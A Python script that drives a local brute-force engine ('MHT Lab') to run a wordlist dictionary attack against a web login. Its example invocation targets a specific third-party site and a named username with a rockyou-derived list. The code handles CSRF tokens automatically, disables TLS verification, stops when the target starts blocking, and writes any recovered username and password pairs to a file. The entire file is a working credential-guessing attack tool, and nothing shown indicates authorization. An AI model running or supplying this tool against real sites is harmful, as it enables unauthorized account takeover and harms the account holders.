#!/usr/bin/env python3
"""Feed a real wordlist file into the running MHT Lab brute engine.

The dashboard textarea is fine for a handful of passwords; this is for the
other case — a few thousand lines that you do not want to paste.

    ./brute-run.py --url https://socialfastmm.com/ \\
                   --user moehtetthar5 \\
                   --wordlist rockyou-top10k.txt \\
                   --threads 3 --delay 0.3 --marker Logout

It talks to the local API (127.0.0.1:8080) with the token from
/opt/mhtlab/mhtlab.env, prints a progress line every 2 s, stops early if the
target starts blocking, and writes whatever it finds to found-<ts>.txt.
"""
import argparse
import functools
import json
import os
import sys
import time
import urllib.error
import urllib.request

# stdout is a file when run under nohup — without this the progress lines sit in
# an 8 KB buffer and the log looks empty for minutes at a time
print = functools.partial(print, flush=True)

DEFAULT_API = "http://127.0.0.1:8080"
DEFAULT_ENV = "/opt/mhtlab/mhtlab.env"


def read_token(path):
    if os.environ.get("LAB_TOKEN"):
        return os.environ["LAB_TOKEN"]
    with open(path) as fh:
        for line in fh:
            if line.startswith("LAB_TOKEN="):
                return line.split("=", 1)[1].strip()
    raise SystemExit("no LAB_TOKEN in %s (set LAB_TOKEN=... instead)" % path)


class Api:
    def __init__(self, base, token):
        self.base = base.rstrip("/")
        self.token = token

    def _req(self, path, payload=None):
        data = None if payload is None else json.dumps(payload).encode()
        req = urllib.request.Request(
            self.base + path, data=data,
            headers={"Content-Type": "application/json", "X-Lab-Token": self.token})
        try:
            with urllib.request.urlopen(req, timeout=30) as r:
                return json.loads(r.read())
        except urllib.error.HTTPError as e:
            try:
                return json.loads(e.read())
            except Exception:
                return {"ok": False, "error": "HTTP %s" % e.code}

    def start(self, cfg):
        return self._req("/api/start", cfg)

    def stop(self):
        return self._req("/api/stop", {})

    def stats(self):
        return self._req("/api/stats")


def fmt(f):
    """found entries arrive as dicts: {'user','pass','note'}"""
    if isinstance(f, dict):
        return "%s : %s" % (f.get("user", "?"), f.get("pass", "?"))
    return str(f)


def load_lines(path):
    with open(path, "r", errors="ignore") as fh:
        out, seen = [], set()
        for line in fh:
            w = line.strip()
            if w and w not in seen and not w.startswith("#"):
                seen.add(w)
                out.append(w)
        return out


def main():
    p = argparse.ArgumentParser(description="run a wordlist through MHT Lab")
    p.add_argument("--url", required=True, help="login POST endpoint")
    p.add_argument("--user", action="append", default=[],
                   help="username (repeatable) or @file")
    p.add_argument("--wordlist", required=True, help="one password per line")
    p.add_argument("--threads", type=int, default=3)
    p.add_argument("--delay", type=float, default=0.3, help="seconds between attempts per thread")
    p.add_argument("--marker", default="Logout", help="success marker (empty = heuristic)")
    p.add_argument("--limit", type=int, default=0, help="use only the first N passwords")
    p.add_argument("--max-blocked", type=int, default=5,
                   help="stop when this many attempts get blocked (0 = never stop)")
    p.add_argument("--api", default=DEFAULT_API)
    p.add_argument("--env", default=DEFAULT_ENV)
    p.add_argument("--out", default="")
    a = p.parse_args()

    users = []
    for u in a.user:
        if u.startswith("@"):
            users.extend(load_lines(u[1:]))
        else:
            users.extend([x.strip() for x in u.split(",") if x.strip()])
    if not users:
        raise SystemExit("need --user (e.g. --user moehtetthar5)")

    pwds = load_lines(a.wordlist)
    if a.limit:
        pwds = pwds[:a.limit]
    if not pwds:
        raise SystemExit("wordlist is empty")

    total_pairs = len(users) * len(pwds)
    print("target   : %s" % a.url)
    print("users    : %s" % ", ".join(users))
    print("passwords: %d   pairs: %d" % (len(pwds), total_pairs))
    print("threads  : %d   delay: %ss" % (a.threads, a.delay))
    print("-" * 62)

    api = Api(a.api, read_token(a.env))
    api.stop()
    time.sleep(0.8)

    r = api.start({
        "url": a.url, "mode": "brute", "bf_mode": "dictionary",
        "user_field": "", "pass_field": "",
        "usernames": "\n".join(users),
        "passwords": "\n".join(pwds),
        "threads": a.threads, "delay": a.delay,
        "success_marker": a.marker,
        "auto_csrf": True, "auto_fields": True, "verify_tls": False,
    })
    if not r.get("ok"):
        raise SystemExit("start failed: %s" % r.get("error"))

    t0 = time.time()
    last = 0
    stopped_early = False
    while True:
        time.sleep(2)
        s = api.stats()
        att = s.get("attempts", 0)
        codes = s.get("codes") or {}
        blocked = s.get("blocked", 0)
        print("  %4ds  attempts=%-6d codes=%-22s blocked=%d  found=%d"
              % (int(time.time() - t0), att, json.dumps(codes), blocked, len(s.get("found") or [])))
        if s.get("found") and len(s["found"]) != last:
            for f in s["found"][last:]:
                print("        HIT  %s" % fmt(f))
            last = len(s["found"])
        if not s.get("active"):
            break
        if a.max_blocked and blocked >= a.max_blocked:
            print("  blocked=%d — stopping (target is throttling)" % blocked)
            api.stop()
            stopped_early = True
            break

    s = api.stats()
    print("-" * 62)
    print("attempts : %s" % s.get("attempts"))
    print("codes    : %s" % json.dumps(s.get("codes") or {}))
    print("blocked  : %s" % s.get("blocked"))
    print("elapsed  : %ds" % int(time.time() - t0))
    found = s.get("found") or []
    if found:
        print("FOUND (%d):" % len(found))
        for f in found:
            print("   %s" % fmt(f))
        path = a.out or ("found-%s.txt" % time.strftime("%Y%m%d-%H%M%S"))
        with open(path, "w") as fh:
            fh.write("\n".join(fmt(f) for f in found) + "\n")
        print("written  : %s" % path)
    else:
        print("FOUND: none")
    if stopped_early:
        sys.exit(2)


if __name__ == "__main__":
    main()
